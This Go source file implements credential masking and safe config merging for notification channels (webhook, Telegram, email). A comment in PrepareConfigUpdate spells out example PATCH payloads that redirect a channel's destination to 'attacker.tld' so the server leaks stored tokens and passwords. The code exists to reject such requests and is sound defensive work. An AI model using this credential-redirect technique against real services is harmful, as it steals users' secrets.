package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for masked values. When the API echoes
// credentials it replaces the real content with a value carrying this prefix,
// and the update endpoint treats a value with this prefix as "keep the stored
// value unchanged".
//
// A prefix rather than an empty string or a fixed constant, so a bit of
// identifiable information can ride along (see MaskedValue), letting users
// tell "which robot this is" without re-pasting the secret.
const MaskedPrefix = "__masked__"

// MaskedValue generates a masked value:
//
//	"__masked__"              original too short, no hint given
//	"__masked__:…ab12cd"      carries the original's last 6 chars as a hint
//
// Exposing only the last 6 characters is deliberate: a webhook URL's
// identifying information is in its tail (WeCom's key, Feishu's robot id),
// while the prefix part is identical across robots and has no identifying
// value. The last 6 characters are not enough to reconstruct the credential,
// but enough for the configurator to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. echoed by the API
// and unmodified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with the channel's credential
// fields replaced by masked values.
//
// An unknown channel kind returns an empty map rather than the original
// config — better for the UI to show "config unavailable" than to hand back
// the raw, possibly credential-bearing content when the channel kind cannot
// be recognized. Non-credential fields are kept as-is so the UI still
// displays normally.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures like headers are treated as one credential
		// wholesale: judging each sub-key would require every channel to
		// declare its own "which sub-keys are credentials" rules — complexity
		// far beyond the payoff.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination changed but
// the caller took no stance on the credential fields". It is returned rather
// than silently passing through or silently dropping credentials; see
// PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys not explicitly re-stated
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "the destination (" + strings.Join(e.Changed, ", ") + ") changed; re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") as well: provide new values, or leave them empty to indicate that credentials are no longer needed. " +
		"The stored credentials are only valid for the previous address, so sending them as-is hands them over to the new address."
}

// PrepareConfigUpdate merges channel config and handles the
// security-sensitive case of "destination changed".
//
// It replaces a bare MergeConfig on the channel-update path, closing a
// demonstrably workable attack: the destination (where messages go) and the
// credentials (what identity sends them) are two independent field sets, and
// MergeConfig keeps the stored value for any "unmentioned key". So anyone who
// can PATCH a channel merely by **changing only the address and saying
// nothing about credentials** gets the server to send the stored real
// credentials to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → hands over username and password after STARTTLS
//
// This path is fully silent and does not rely on redirects (so rejecting
// cross-host jumps does not stop it), and it directly defeats this package's
// masking goal — "credentials are never echoed to the browser".
//
// Rule: as soon as any destination key is set to a new value, the caller must
// explicitly re-state **every** credential key:
//   - new value given → use it
//   - explicit empty string → the field no longer needs a credential (clear
//     semantics preserved)
//   - masked value passed back as-is / key simply not mentioned → reject
//
// The third case is rejected too because a "masked value" means precisely
// "keep using the old credential", and the old credential is only valid for
// the old address. "Auto-dropping credentials" is deliberately not done — for
// optional credential fields (webhook's headers, email's password) it would
// silently become "auth gone but the API returns 200", harder to debug than
// an error. Better to make the operator fill it in once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("unknown channel kind: %q", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// A non-string credential value (e.g. webhook's headers object) embedding
	// the mask literal means the caller stuffed the "keep original" sentinel
	// inside a structure. MergeConfig only recognizes "a string with the
	// prefix" as masked; this shape would be stored as an ordinary object —
	// the literal "__masked__" really lands in the DB, after which auth
	// silently fails with no error anywhere. Reject it instead.
	//
	// This check must come **first**: when the address is unchanged the early
	// return fires, so placing it later would cover only the "changed
	// address" path (the first version misplaced it exactly like that, and
	// the tests caught it immediately).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys actually changed. A masked value counts as
	// "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged: plain merge (masked values keep the original,
		// empty strings clear, the rest overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// Address changed: require an explicit stance on every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submissions embedding the mask sentinel
// inside non-string structures.
//
// The masking mechanism's premise is "the whole value is a string". Object
// fields like webhook's headers can only be masked wholesale (written as the
// string "__masked__") or submitted wholesale; stuffing the sentinel inside
// the object neither expresses "keep unchanged" nor avoids being stored as a
// real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("field %s embeds the mask sentinel (%q); leave the whole field empty to keep the stored value, or submit the whole field as new content — the sentinel cannot be tucked inside a structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares two config values for equivalence. Comparing via
// JSON serialization also handles type drift — the frontend submits the port
// as a number while the DB reads it back as float64, so a plain == would
// misjudge.
//
// "Blank" must be normalized before comparing: an empty string and "key
// absent" are the same state in this config model, because MergeConfig treats
// an empty string as an explicit clear and deletes the key outright. Without
// normalization, an optional destination field left permanently blank
// (Telegram's base_url is the only such field: blank means use the official
// address) walks this path —
//
//	created with base_url:""  →  first save has MergeConfig delete the key
//	→ on the second save incoming is "" and stored lacks the key, judged "address changed"
//	→ credentials are masked → 400 "destination changed, re-enter the credential fields too"
//
// Every subsequent save then fails unless the user re-pastes the Bot Token —
// without having changed anything.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a config value is "blank".
// The criterion must match MergeConfig's clear check
// (strings.TrimSpace(s) == ""), otherwise a gap opens where "MergeConfig says
// delete, sameConfigValue says it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, for channel config updates.
//
// Rules:
//   - keys masked in incoming → keep stored's original value (the user did
//     not change this field)
//   - keys with empty-string values in incoming → treated as an explicit
//     clear, delete the key
//   - other keys → overwritten with incoming's value
//   - keys in stored but not incoming → kept (partial-update semantics)
//
// Whether an empty string counts as "clear" needs to be explicit: the
// frontend form submits unfilled fields as empty strings, and writing them as
// valid values would genuinely clear fields meant to be "left blank to keep
// the original". Explicit clearing is chosen because the user has no other
// way to express removing a mis-set field (dropping the field could
// distinguish "not provided" from "provided empty", but the UI does not use
// that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unmodified, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
